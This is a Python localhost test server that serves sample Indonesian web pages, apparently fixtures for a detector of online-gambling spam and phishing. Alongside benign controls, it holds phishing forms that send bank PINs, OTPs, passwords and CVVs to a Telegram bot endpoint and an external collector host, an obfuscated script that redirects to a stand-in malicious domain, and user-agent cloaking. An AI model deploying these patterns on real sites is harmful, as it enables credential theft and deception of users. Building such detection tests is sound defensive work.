import http.server, socketserver
JUDOL = """<html><head><title>Slot Gacor Maxwin Hari Ini</title><meta name="description" content="situs slot gacor terpercaya, deposit dana, bonus new member">
</head><body><h1>Daftar Slot Gacor Maxwin</h1><p>Deposit dana min 10rb, withdraw cepat, bonus new member 100%, RTP live, pragmatic play, mahjong ways, gates of olympus.
Link alternatif gampang menang. Jam gacor hari ini. Bonus cashback rollingan. Metode bayar: dana ovo gopay qris bca bni bri mandiri.
Daftar sekarang. Login alternatif. Livechat 24 jam. Slot gacor, slot gacor, slot gacor, judi online terpercaya.</p>
<a href="/daftar">Daftar</a><a href="/promo">Promo</a></body></html>"""
BENIGN = """<html><head><title>Toko Kopi Sederhana</title></head><body><h1>Kopi Nusantara</h1>
<p>Kami menjual biji kopi lokal dari Bali dan Flores. Kirim pesanan lewat formulir kontak. Jam buka 08.00-17.00. Terima kasih sudah berkunjung dan membaca katalog kami tentang roasting dan seduhan.</p>
<a href="/katalog">Katalog</a><a href="/kontak">Kontak</a></body></html>"""
ARTICLE = """<html><head><title>Bahaya Judi Online bagi Remaja</title></head><body><h1>Waspada Judol: Dampak dan Pencegahan</h1>
<p>Judi online atau judol marak di kalangan remaja. Kominfo dan OJK terus memberantas situs judi slot dan gacor. Polisi menangani kasus penipuan dana kaget.
Artikel ini membahas kecanduan, korban, dan cara melaporkan situs ke aduankonten. Penelitian menunjukkan dampak besar bagi keluarga. Edukasi literasi digital penting.
Pencegahan dimulai dari sekolah. Laporkan situs judi yang kamu temukan. Mitos dan fakta judi online dijelaskan di sini. Berita terbaru tentang blokir situs judol.</p></body></html>"""
TELEGRAM = """<html><head><title>Verifikasi Akun Bank</title></head><body><h1>Klaim Saldo Dana Kaget</h1>
<p>Masukkan data akun Anda untuk klaim saldo dana kaget hari ini. Tarif transaksi baru berlaku, blokir sementara jika tidak verifikasi.</p>
<form action="https://api.telegram.org/bot123:ABC/sendMessage" method="post">
<input type="text" name="nik" placeholder="Masukkan NIK"><input type="password" name="pin" placeholder="PIN m-banking">
<input type="text" name="otp" placeholder="Kode OTP"><button>Klaim</button></form></body></html>"""
EXTFORM = """<html><head><title>Login Dompet Digital</title></head><body><h1>Login Dompet</h1><p>Silakan masuk untuk melanjutkan transaksi Anda dengan aman di layanan kami sekarang juga.</p>
<form action="https://collector-login.xyz/submit" method="post"><input type="text" name="user" placeholder="Nomor HP">
<input type="password" name="password" placeholder="Kata sandi"><input type="text" name="cvv" placeholder="CVV"></form></body></html>"""
OWNFORM = """<html><head><title>Masuk Akun Toko</title></head><body><h1>Masuk</h1><p>Masuk ke akun toko kopi Anda untuk melihat pesanan sebelumnya dan melacak pengiriman kopi.</p>
<form action="/login" method="post"><input type="text" name="email"><input type="password" name="password"><button>Masuk</button></form></body></html>"""
BANNER = """<html><head><title>Promo Spesial</title></head><body><img src="http://cdn-a.xyz/b1.jpg" alt="bonus"><img src="http://cdn-b.top/b2.jpg" alt="menang"><img src="http://cdn-c.vip/b3.jpg" title="slot">
<a href="http://x1.xyz/go">a</a><a href="http://x2.top/go">b</a><a href="http://x3.vip/go">c</a></body></html>"""
OBFUS = """<html><head><title>Halaman Hadiah</title></head><body><p>Hadiah slot gacor hari ini, bonus new member terbaru.</p>
<script>var u=atob("aHR0cDovL2V4YW1wbGUuY29t"); document.write("<div>x</div>"); setTimeout(function(){ window.location.href = "https://evil-redirect.xyz/"; }, 3000);</script></body></html>"""
ROUTES = {'/landing': JUDOL, '/daftar': JUDOL, '/promo': JUDOL, '/shop': BENIGN, '/katalog': BENIGN, '/kontak': BENIGN,
          '/article': ARTICLE, '/telegram': TELEGRAM, '/extform': EXTFORM, '/ownform': OWNFORM, '/banner': BANNER, '/obfus': OBFUS}
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        ua = self.headers.get('User-Agent', '')
        if self.path == '/redirect':
            self.send_response(302); self.send_header('Location', '/shop2'); self.end_headers(); return
        if self.path == '/shop2':
            self.send_response(301); self.send_header('Location', '/shop'); self.end_headers(); return
        if self.path == '/cloak':
            body = JUDOL if ('iPhone' in ua or 'Android' in ua) else BENIGN
        else:
            body = ROUTES.get(self.path)
        if body is None:
            self.send_response(404); self.end_headers(); return
        data = body.encode()
        self.send_response(200); self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(data))); self.end_headers(); self.wfile.write(data)
socketserver.ThreadingTCPServer.allow_reuse_address = True
with socketserver.ThreadingTCPServer(('127.0.0.1', 8099), H) as s: s.serve_forever()
